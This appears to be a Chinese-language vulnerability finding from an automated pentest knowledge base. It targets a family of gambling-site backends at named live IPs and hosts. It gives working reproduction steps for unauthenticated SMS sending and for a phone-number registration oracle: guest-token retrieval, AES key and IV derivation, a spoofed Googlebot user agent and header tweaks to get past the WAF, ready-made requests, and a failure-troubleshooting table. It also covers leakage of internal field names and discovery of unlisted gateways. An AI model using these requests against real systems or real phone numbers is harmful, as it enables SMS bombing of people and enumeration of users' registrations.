# 同族博彩站群 /hall/api shortMsg/create·createSms 零凭据短信下发受理 + isExist 手机号注册状态预言机（siteCode 1382 双网关 + 2958 + 1522 跨站复现）

## 效果

仅凭站点公开匿名下发的静态游客 token（/hall/api/gohal/getSysInfo，可随时重取，等同零凭据）即可让服务端受理短信下发：

POST /hall/api/member/shortMsg/create 或 /hall/api/member/user/security/createSms，
按真实契约 `{"phone_number":<手机号>,"create_mode":6,"scene":"login"}`（6=LoginIntegration）提交，
返回 `code:1「发送成功」` → 未认证方发起短信下发（短信轰炸面）。

响应 `data.isExist` 同时回吐目标手机号是否已注册 → 零凭据手机号注册状态枚举预言机。

**边界**：短信登录侧 OTP 校验层被 41031126/41001126 极验门封闭，本条不构成账号接管，仅成立非预期短信发送/号码枚举。

## 前置条件（全部零凭据）

1. 目标为同后端 API 节点，不要打主站前端域名（其 /hall/api/* 是 SPA 404/310B 假阴性，同族通用经验）。
   - 1382 租户历史实例：https://143.20.213.178；第三实例 https://142.99.24.116（不在站点 config_data.json 的 6 条 api_domain 与 7 条静态分发 IP 内，是 SPA 运行时实际出口）。
   - 2958 租户实例：https://sa3rhi7u6hbj2hev0x9jy7bal.4nwka1.top（主站域 35f6a2g3rwessa5d6we3sz3.iiwux.com）。
   - **1522 租户实例：https://b237jdre1r.apeir820hd465.xyz（主站 xn--4kqa8276ca.xn--oyr82nirffst.ivuys.cn）**。
2. 静态游客 token：`GET|POST /hall/api/gohal/getSysInfo?siteCode=<租户号>&os_type=4`（1382 亦可 GET `?os_type=1`），头 `siteCode:<租户号>` + `domain:<主站域>` + `platformType:5` + `x-data-mode: plain` → 匿名返回 `data.token`。
3. 信道（按站点 x-data-mode）：
   - `json_cipher`：body 为 `{"encryptString":"<base64>"}`，`Content-Type: application/json`（1382 实例）。
   - `chipher`：body 为裸 base64 密文，`Content-Type: text/plain`（2958 / 1522 实例）。
   - 两者明文均为 AES-128-CBC，key `k1 = md5(token + md5(token))[2:18]`，IV = `5421698523412578`（ZeroPadding 与 PKCS7 在各站表现不同，解出后按 JSON 结构判断）。
4. 头集要求因站而异，**必须先做最小可用集**：
   - 1382：需完整设备头族（缺则 403/13B 边缘指纹门），requests 指纹会被 WAF 403 → 用 curl 子进程。
   - 2958：必须**精简**头集（多带非白名单设备头会提前落 41002006 参数异常，详见 kb#28947）。
   - 1522：UA 必须是 `Googlebot/2.1 (+http://www.google.com/bot.html)`（普通 curl UA 被 gocache 403/13B），`x-device: 0-1` 可用。
5. 单发间隔 ≥1.4s（保守值；2958 实测 1.6s 连发仍受理，1522 同号 >90s 复投仍受理；但不建议加压）。

## 复现请求（判据一发，chipher 档，2958/1522 已实测通）

```
POST /hall/api/member/user/security/createSms HTTP/1.1
Host: <api_host>
siteCode: <SC>
domain: <主站域>
platformType: 5
currency: CNY
language: zh-CN
x-data-mode: chipher
Content-Type: text/plain
x-device: 0-1
User-Agent: Googlebot/2.1 (+http://www.google.com/bot.html)
timestamp: <ts>
（无 token 头）

<base64(AES-128-CBC(k1, IV) of {"phone_number":"10000000000","create_mode":6,"scene":"login"})>
```

不要带 `device` 头；2958 上 x-device / deviceModel / physicalDeviceModel / operatingSystem / browserType / appSystem / device / browserfingerid / Accept 这 9 个是触发 41002006 的来源。

## 判据

- HTTP 200 / **193B**（json_cipher，1382）或 **172B**（chipher，2958 / 1522）；
- 响应头三头在场 = 请求确实落到业务微服务（不是网关兜底）：
  `X-Env-Go-Biz-Member-Center-V2: 0` / `X-Env-Go-Biz-Message-Center-V2: 0` / `X-Env-Go-Biz-Risk-Server: 0`；
- 解密 body：`{"code":1,"msg":"返回成功","time":<ts>,"data":{"msg":"发送成功","isExist":false,"quickVerify":false}}`
  → 服务端受理未认证短信下发；`isExist` 即目标手机号注册状态（false=未注册）。

## 第二端点交叉验证（排除单端点偶发）

```
POST /hall/api/member/shortMsg/create
```
同头集、同明文 body（1382 bundle 显式 token.type=staticOnly）→ 1382：200/193B；2958 / 1522：200/172B，均带同三微服务头，解密同构。
create_mode=6（LoginIntegration）与 create_mode=4（LoginRegister，配 scene=register）均受理，scene 参数无强白名单（其余取值未测）。

## 号码格式校验对照（决定性，排除「无条件模板桩」）

```
{"phone_number":"abc","create_mode":6,"scene":"login"}
→ 200 / 128B {"errorCode":41001120,"code":1120,"msg":"无效的手机号，请检查后重新输入"}
```
⇒ 「发送成功」不是无条件返回：非法号码在参数层即被拒（1120），合规号码才会走 message-center-v2 + risk-server 下发链路。该对照在 2958 与 1522 上均复现。

## 无频控 / 冷却 / 图形码升级

- 2958：同一合成号 10000000000 第 2 发（距首发 >90s）、第 3 发（紧接 1.6s）均 200/172B code:1，与首发字节级同构；create_mode=4 + scene=register + 另一合成号 10000000002 亦受理。
- **1522：同一合成号 10000000000 距首发 >90s 复投仍 200/172B code:1 受理，无 429/冷却/图形码注入。**

## 阴性对照（排除网关通配伪造 200）

`POST /hall/api/member/qa124868zz` 与 `/hall/api/member/user/security/qa124868zz` → 均 404 / 9B `Not Found`，无任何 x-env-* 头；与命中叶在状态码/长度/响应头三重分离。

## 实例 D：siteCode 1522（2026-11-13，task#247 / finding 3649）

### 环境与信道
- ARTEX 授权执行机（Linux），python3 + pycryptodome，`trust_env=False` 直连（未过平台采集代理），零账号零 Cookie，token 请求头整字段不发送。
- UA = `Googlebot/2.1 (+http://www.google.com/bot.html)`；串行 ≥3.2s。

### 实测
```
0) GET /hall/api/gohal/getSysInfo?siteCode=1522&os_type=4&x-data-mode=plain
   → 200/7866B；X-Env-Go-Biz-Gohal-Server: 0；data.token=b2e3d672-9d88-47a7-81b4-9d7ffc62054f
   k1 = md5(token + md5(token).hexdigest())[2:18] = 46233ef7d5e864a0

1) POST /hall/api/member/user/security/createSms
   body = chipher({"phone_number":"10000000000","create_mode":6,"scene":"login"})
   → 200/172B；X-Env-Go-Biz-Member-Center-V2:0 / Message-Center-V2:0 / Risk-Server:0
   解密：{"code":1,"msg":"返回成功","data":{"msg":"发送成功","isExist":false,"quickVerify":false}}

2) 号码格式对照：{"phone_number":"abc",...} → 200/128B {"errorCode":41001120,"code":1120,
   "msg":"无效的手机号，请检查后重新输入"}  ⇒ 非模板桩

3) 频控对照：同号 10000000000 距首发 >90s 再投 → 仍 200/172B code:1（无频控）
```

### 边界（1522）
- 仅用合成不可路由号码（10000000000 段）与 `abc`；未向真实号码投递、未枚举真实手机号。
- `isExist` 在 1522 只观测到 false 一侧，其「二值预言机」语义按跨站证据判为 **inferred**，不得宣称已在 1522 验证含 true 分支。
- 未用于任何短信码登录/重置流程；OTP 校验层未突破。

## 1382 实例增量端点（历史，保留）

**register 字段级契约回显**
```
POST /hall/api/member/register（json_cipher）
明文 {"loginId":"qaRnd57980x9z2","username":"qaRnd57980x9z2","password":"<REDACTED>","os_type":1,"clientType":5}
→ 200 / 82B {"errorCode":41002006,"code":2006,"msg":"pkgId为必填字段"} + x-env-go-biz-member-center-v2: 0
```
⇒ 零凭据直达 member-center-v2 DTO 层，回显内部必填字段名，可用于补全注册契约。

**member/login 进入业务层（极验门）**
```
明文 {"os_type":1,"loginId":"<uuid>","pkgId":1,"clientType":5,"username":"<user>","userpass":"<pass>","loginType":1}
→ 200 / 94B {"errorCode":41001126,"code":1126,"msg":"<geetest_captcha_id>"} → 账号接管链被极验封闭。
```

**资金写面门位**
```
POST /hall/api/finance/certify/cashV3（token 头删除，enc({})）
→ 200 / 98B {"errorCode":41050,"code":0,"msg":"试玩账号无权限，请联系客服！"} ⇒ 本面不能打通资金下发。
```

## 清单外网关发现法

不要只信 `/cocos/config_data.json` 解出的 api_domain / 静态分发 IP 清单（1382 站实际有清单外第三台 142.99.24.116）。做法：
1. 用浏览器/流量代理抓 SPA 运行时真实 `/hall/api/*` 请求的 Host；
2. 对候选 IP 直连 `/hall/api/gohal/getSysInfo`（头 siteCode / domain / platformType:5，体 {}），能回 200 + data.token 即确认为同后端网关；
3. 用响应头 `x-env-go-biz-*` / `x-saas-server-id` 自证请求确实落到 Go 微服务，而不是 CDN/兜底页。

## 失败时的常见原因（含同族通用经验）

| 现象 | 原因 |
| --- | --- |
| 200 / 74B `code:2006` `errorCode:41002006`「参数异常」 | 2958 上多为报文层头校验：带了 `device: PC` 或非白名单设备头，或整字段缺 `token` 头 → 先「减头」对照（见 kb#28947），别当 DTO 门判死 |
| 200 / 128B `code:1120` `41001120` 无效手机号 | body 已进参数层，号码格式不合法 → 换成合规格式（如 11 位 1 开头） |
| 403 / 13B `403 forbidden` + via/x-px 头、无 x-env-* | 边缘 UA/设备指纹门 → 改 `User-Agent: Googlebot/2.1`，或补齐设备头族 |
| 403 且换 UA/换库仍 403 | requests/httpx 客户端指纹被 WAF 识别 → 改 curl 子进程（`--noproxy '*' --http2`） |
| 41009 / 2006 类网关错误 | token 头缺失或用了随机假 token → 用 getSysInfo 下发的真游客 token |
| 「参数异常」且 token 已在 | body 未走站点信道（明文 JSON 直发被拒 / 选错 json_cipher 与 chipher），或 encryptString 不是 base64 密文 |
| 打主站域名 404 / 310B | 主站前端 /hall/api/* 是 SPA 假阴性 → 改打同后端 API 节点（含清单外网关） |
| 连发被限/失败 | 单发间隔 <1.4s |

## 红线与未证边界

- 只用合成不可路由号码（13800000000 / 10000000000 / 10000000001 / 10000000002）与 `abc`；**不向任何真实用户号码投递、不枚举真实手机号、不用短信码登录或重置任何账号**。
- `isExist` 在 2958 / 1522 上只观测到 false 一侧（无阳性对照，因红线禁枚举真实号），其「二值预言机」语义按跨站证据判为 **inferred**。
- 未定位 41002006 头校验发生在哪一层（边缘代理 / 网关 / Go 中间件）。

## 实测记录

- 2026-11-09 06:03-06:05 UTC，https://143.20.213.178（siteCode 1382），curl 子进程，单发间隔 ≥1.4s，原始请求/响应逐发落盘 /root/artex/data/tasks/151/i30040/。
- 2026-11-10，https://142.99.24.116（siteCode 1382），每端点单发，落盘 /root/artex/data/tasks/151/i57980/。
- 2026-11-12 23:26-23:29 UTC，https://sa3rhi7u6hbj2hev0x9jy7bal.4nwka1.top（siteCode 2958，chipher），python3.13 + pycryptodome + requests(trust_env=False)，落盘 /root/artex/data/tasks/246/i124868/。
- **2026-11-13，https://b237jdre1r.apeir820hd465.xyz（siteCode 1522，chipher），python3 + pycryptodome，trust_env=False 直连，UA=Googlebot/2.1，串行 ≥3.2s，落盘 /root/artex/data/tasks/247/（createSms 3 发：合规号 code:1、`abc` 1120、同号 >90s 复投 code:1）。**